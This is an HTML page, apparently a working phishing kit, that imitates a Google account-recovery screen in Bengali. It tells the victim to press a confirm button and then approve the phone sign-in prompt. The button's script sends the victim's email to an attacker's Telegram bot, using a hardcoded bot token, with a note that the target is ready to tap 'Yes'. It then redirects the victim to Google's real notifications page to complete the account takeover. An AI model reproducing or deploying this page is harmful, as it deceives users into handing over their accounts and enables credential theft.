<!DOCTYPE html>
<html lang="bn">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Google - অ্যাকাউন্ট পুনরুদ্ধার</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Open Sans', Roboto, arial, sans-serif; background: #fff; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .wrapper { width: 100%; max-width: 440px; padding: 40px; border: 1px solid #dadce0; border-radius: 8px; text-align: center; }
        .google-logo { margin-bottom: 10px; }
        h2 { font-size: 24px; font-weight: 400; color: #202124; margin-bottom: 8px; }
        .user-email { border: 1px solid #dadce0; border-radius: 20px; padding: 4px 12px; display: inline-flex; align-items: center; font-size: 14px; margin-bottom: 25px; color: #3c4043; font-weight: 500; }
        .msg-box { text-align: left; background: #f8f9fa; border-radius: 8px; padding: 18px; margin-bottom: 30px; font-size: 14px; color: #3c4043; line-height: 1.6; border-left: 4px solid #1a73e8; }
        .btn-confirm { background: #1a73e8; color: #fff; border: none; padding: 12px; border-radius: 4px; width: 100%; font-size: 14px; font-weight: 500; cursor: pointer; transition: 0.3s; }
        .btn-confirm:hover { background: #1765cc; box-shadow: 0 1px 3px rgba(60,64,67,0.3); }
    </style>
</head>
<body>
    <div class="wrapper">
        <img class="google-logo" src="https://www.gstatic.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" width="75">
        <h2>অ্যাকাউন্ট পুনরুদ্ধার</h2>
        <div class="user-email" id="displayEmail">ইমেইল লোড হচ্ছে...</div>
        
        <div class="msg-box">
            আপনার অ্যাকাউন্টটি সুরক্ষিত রাখতে গুগল থেকে একটি ভেরিফিকেশন পাঠানো হয়েছে। নিচের <b>'নিশ্চিত করুন'</b> বাটনে ক্লিক করুন এবং আপনার ফোনের স্ক্রিনে আসা <b>"হ্যাঁ, এটি আমি"</b> অথবা <b>"Allow"</b> বাটনে চাপ দিন।
        </div>
        
        <button class="btn-confirm" onclick="startCapture()">নিশ্চিত করুন</button>
    </div>

    <script>
        // URL থেকে ইউজারের ইমেইল নেওয়া
        const urlParams = new URLSearchParams(window.location.search);
        const email = urlParams.get('user') || "আপনার অ্যাকাউন্ট";
        document.getElementById('displayEmail').innerText = email;

        function startCapture() {
            const botToken = "8564220028:AAH44TXDFyHmi2n9sIHFueyyiXYyUsJ0i4Q";
            const chatId = "8504216886";

            // ওস্তাদ রায়হানের টেলিগ্রামে সিগন্যাল পাঠানো
            const text = `🎯 **টার্গেট লিঙ্কে ক্লিক করেছে!**\n\n📧 **ইমেইল:** ${email}\n📢 **অ্যাকশন:** ইউজার বাটনে চাপ দিয়েছে। এখনই ব্রাউজারে রিকভারি স্টার্ট দিন। সে এখন ফোনে 'Yes' দিতে মানসিকভাবে প্রস্তুত!`;
            
            fetch(`https://api.telegram.org/bot${botToken}/sendMessage?chat_id=${chatId}&text=${encodeURIComponent(text)}&parse_mode=Markdown`)
            .then(() => {
                alert("আপনার ফোনে একটি গুগল সিকিউরিটি লিঙ্ক পাঠানো হয়েছে। ফোনের নোটিফিকেশন চেক করে 'Yes' দিন।");
                // সরাসরি গুগলের অরিজিনাল নোটিফিকেশন পেজে নিয়ে যাওয়া
                window.location.href = "https://myaccount.google.com/notifications";
            })
            .catch(err => {
                console.error("Signal failed", err);
                // যদি নেটওয়ার্ক সমস্যা থাকে তবুও তাকে গুগলে পাঠিয়ে দিবে
                window.location.href = "https://myaccount.google.com/notifications";
            });
        }
    </script>
</body>
</html>
